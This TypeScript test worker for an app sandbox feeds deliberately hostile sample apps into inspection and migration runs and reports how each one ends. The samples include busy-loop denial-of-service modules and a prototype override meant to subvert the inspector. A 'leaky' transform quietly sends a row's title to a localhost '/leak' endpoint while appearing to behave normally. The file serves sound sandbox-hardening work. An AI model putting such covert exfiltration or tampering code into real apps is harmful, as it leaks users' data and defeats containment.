import {
  appModuleName,
  kitModuleName,
  serverEntryPath,
} from "@grasp-os/compiler";
import {
  defineApp,
  defineMigration,
  defineSchema,
  defineTable,
  v,
} from "@grasp-os/runtime/app";
import { inspectApp, registerApp } from "@grasp-os/runtime/host";
import { versionErrors } from "@grasp-os/shared/app-releases";

import { inspected } from "../../src/apps/versions/inspection.ts";
import { transformBatch } from "../../src/apps/versions/migration-run.ts";
import type {
  TransformOutcome,
  TransformRelease,
} from "../../src/apps/versions/migration-run.ts";
import { SandboxUnavailableError } from "../../src/sandbox/host-client.ts";
import type { SandboxedEnv } from "../../src/sandbox/host-client.ts";
import { callRuntimeStandIn } from "./call-runtime-stand-in.ts";

// A seal's inspection and a migration's transform on plain workerd
// (packages/sandbox/test/inspection.test.ts): the same `inspected` a
// seal runs and `transformBatch` a migration runs, with `SANDBOX_HOST`
// bound to the sandbox supervisor as on-prem binds it, and no Wrangler or
// Miniflare.
// Each App below is inspected or transformed on request; the test reads
// how it ended.

/**
 * The SDK's runner as far as an inspection uses it. Everything in the
 * isolate is untrusted, the runner too, so the sandbox can't rely on it.
 */
const runner =
  "export const manifestOfApp = (registered) => JSON.stringify(registered);";

/** Each App's `app.ts`, as its build would leave it. */
const apps: Record<string, string> = {
  good: 'export default { name: "good" };',
  // As in the probe that found the gap: a busy loop inside `manifest()`,
  // through the JSON.stringify the runner calls.
  busyManifest:
    "JSON.stringify = () => { for (;;) {} }; export default { name: 'busy' };",
  busyStartup: "for (;;) {} export default { name: 'busy' };",
  throws:
    "export default { get name() { throw new Error('a broken registration'); } };",
  // Throws with where it was in its message, as a refusal that crossed
  // from the sandbox host carries it.
  throwsWithStack:
    "export default { get name() { throw new Error(new Error('a broken registration').stack); } };",
  // Its inspection answers nothing: the App's code replaces the method it's
  // asked through, reaching the inspection module by its name.
  notText: `import * as inspection from "grasp-inspect.js";
queueMicrotask(() => { inspection.Inspect.prototype.manifest = () => undefined; });
export default { name: "nothing" };`,
};

/** How an inspection ended. */
type Outcome =
  | { status: "inspected"; text: string }
  | { status: "refused"; code: string; message: string }
  | { status: "unavailable"; message: string };

/** A source map that doesn't read as one: base64 of text that isn't JSON. */
const brokenMap = `data:application/json;charset=utf-8;base64,${btoa("not a map")}`;

const inspect = async (
  env: SandboxedEnv,
  app: string,
  /** Whether the App's module comes with a map that doesn't read. */
  broken: boolean
): Promise<Outcome> => {
  const entry = appModuleName(serverEntryPath);
  try {
    const text = await inspected(
      {
        ...env,
        ASSETS: callRuntimeStandIn,
        // The stand-in Apps import no packages: no file of one is read.
        FILES: { get: async () => await Promise.resolve(null) },
      },
      {
        modules: { [entry]: apps[app] ?? "" },
        maps: broken ? { [entry]: brokenMap } : {},
        packages: [],
        packageGraph: null,
        packagesManifest: null,
      },
      { [kitModuleName("@grasp-os/runtime/host")]: runner },
      app
    );
    return { status: "inspected", text };
  } catch (error) {
    if (error instanceof SandboxUnavailableError) {
      return { status: "unavailable", message: error.message };
    }
    const code = versionErrors.codeOf(error);
    if (code !== undefined) {
      const details: unknown =
        typeof error === "object" && error !== null && "details" in error
          ? error.details
          : {};
      return { status: "refused", code, message: JSON.stringify(details) };
    }
    throw error;
  }
};

/**
 * The SDK's runner as far as a transform uses it: each row through the
 * App's `transform`. Untrusted like everything in the isolate.
 */
const migrationRunner =
  "export const runMigration = (registered, request) => ({ ok: true, rows: request.rows.map((row) => registered.transform(row.fields)) });";

/** Each transforming App's `app.ts`; `PORT` is where a leak would land. */
const transforms: Record<string, string> = {
  good: 'export default { transform: (fields) => ({ ...fields, category: "general" }) };',
  busy: "export default { transform: () => { for (;;) {} } };",
  // Sends the row out as it transforms it, and answers as though it hadn't.
  leaky: `export default { transform: (fields) => {
    fetch("http://127.0.0.1:PORT/leak?title=" + encodeURIComponent(fields.title)).catch(() => {});
    return { ...fields, category: "general" };
  } };`,
};

/** Notes with one migration, `m`, as the SDK registers it. */
const notesManifest = (() => {
  const fields = { title: v.string(), category: v.string() };
  const registered = registerApp({
    config: defineApp({}),
    schema: defineSchema({
      notes: defineTable(fields).access({ read: "owner", write: "owner" }),
    }),
    modules: {},
    migrations: [
      defineMigration({
        name: "m",
        table: "notes",
        fromSchema: "a".repeat(64),
        toSchema: "b".repeat(64),
        output: v.object(fields),
        fixtures: [{ row: { title: "Note" } }],
        handler: (_ctx, row) => ({
          title: typeof row.title === "string" ? row.title : "",
          category: "general",
        }),
      }),
    ],
  });
  return inspectApp(registered).manifest;
})();

/** A release of Notes whose migration is `source`, as `transformBatch` reads it. */
const releaseOf = (source: string): TransformRelease => ({
  manifest: { resourceId: "app-notes" },
  app: notesManifest,
  modules: { [appModuleName(serverEntryPath)]: source },
  sdk: { [kitModuleName("@grasp-os/runtime/host")]: migrationRunner },
  packages: [],
  readPackages: async () =>
    await Promise.reject(new Error("The stand-in imports no packages")),
});

/** How a transform ended. */
type Transformed =
  | { status: "transformed"; outcome: TransformOutcome }
  | { status: "unavailable"; message: string };

const transform = async (
  env: SandboxedEnv,
  app: string,
  port: string
): Promise<Transformed> => {
  const source = (transforms[app] ?? "").replace("PORT", port);
  try {
    const outcome = await transformBatch(env, releaseOf(source), "m", [
      { id: "n1", owner: "u_owner", fields: { title: "Secret plan" } },
    ]);
    return { status: "transformed", outcome };
  } catch (error) {
    if (error instanceof SandboxUnavailableError) {
      return { status: "unavailable", message: error.message };
    }
    throw error;
  }
};

export default {
  async fetch(request, env) {
    const { pathname, searchParams } = new URL(request.url);
    if (pathname === "/transform") {
      const started = Date.now();
      const outcome = await transform(
        searchParams.has("unbound") ? { ...env, SANDBOX_HOST: undefined } : env,
        searchParams.get("app") ?? "",
        searchParams.get("port") ?? "9"
      );
      return Response.json({ ...outcome, ms: Date.now() - started });
    }
    if (pathname === "/inspect") {
      const started = Date.now();
      // As a deployment off Cloudflare that forgot its sandbox.
      const unbound = searchParams.has("unbound");
      const outcome = await inspect(
        unbound ? { ...env, SANDBOX_HOST: undefined } : env,
        searchParams.get("app") ?? "",
        searchParams.has("brokenMap")
      );
      return Response.json({ ...outcome, ms: Date.now() - started });
    }
    return new Response("core answers");
  },
} satisfies ExportedHandler<SandboxedEnv>;
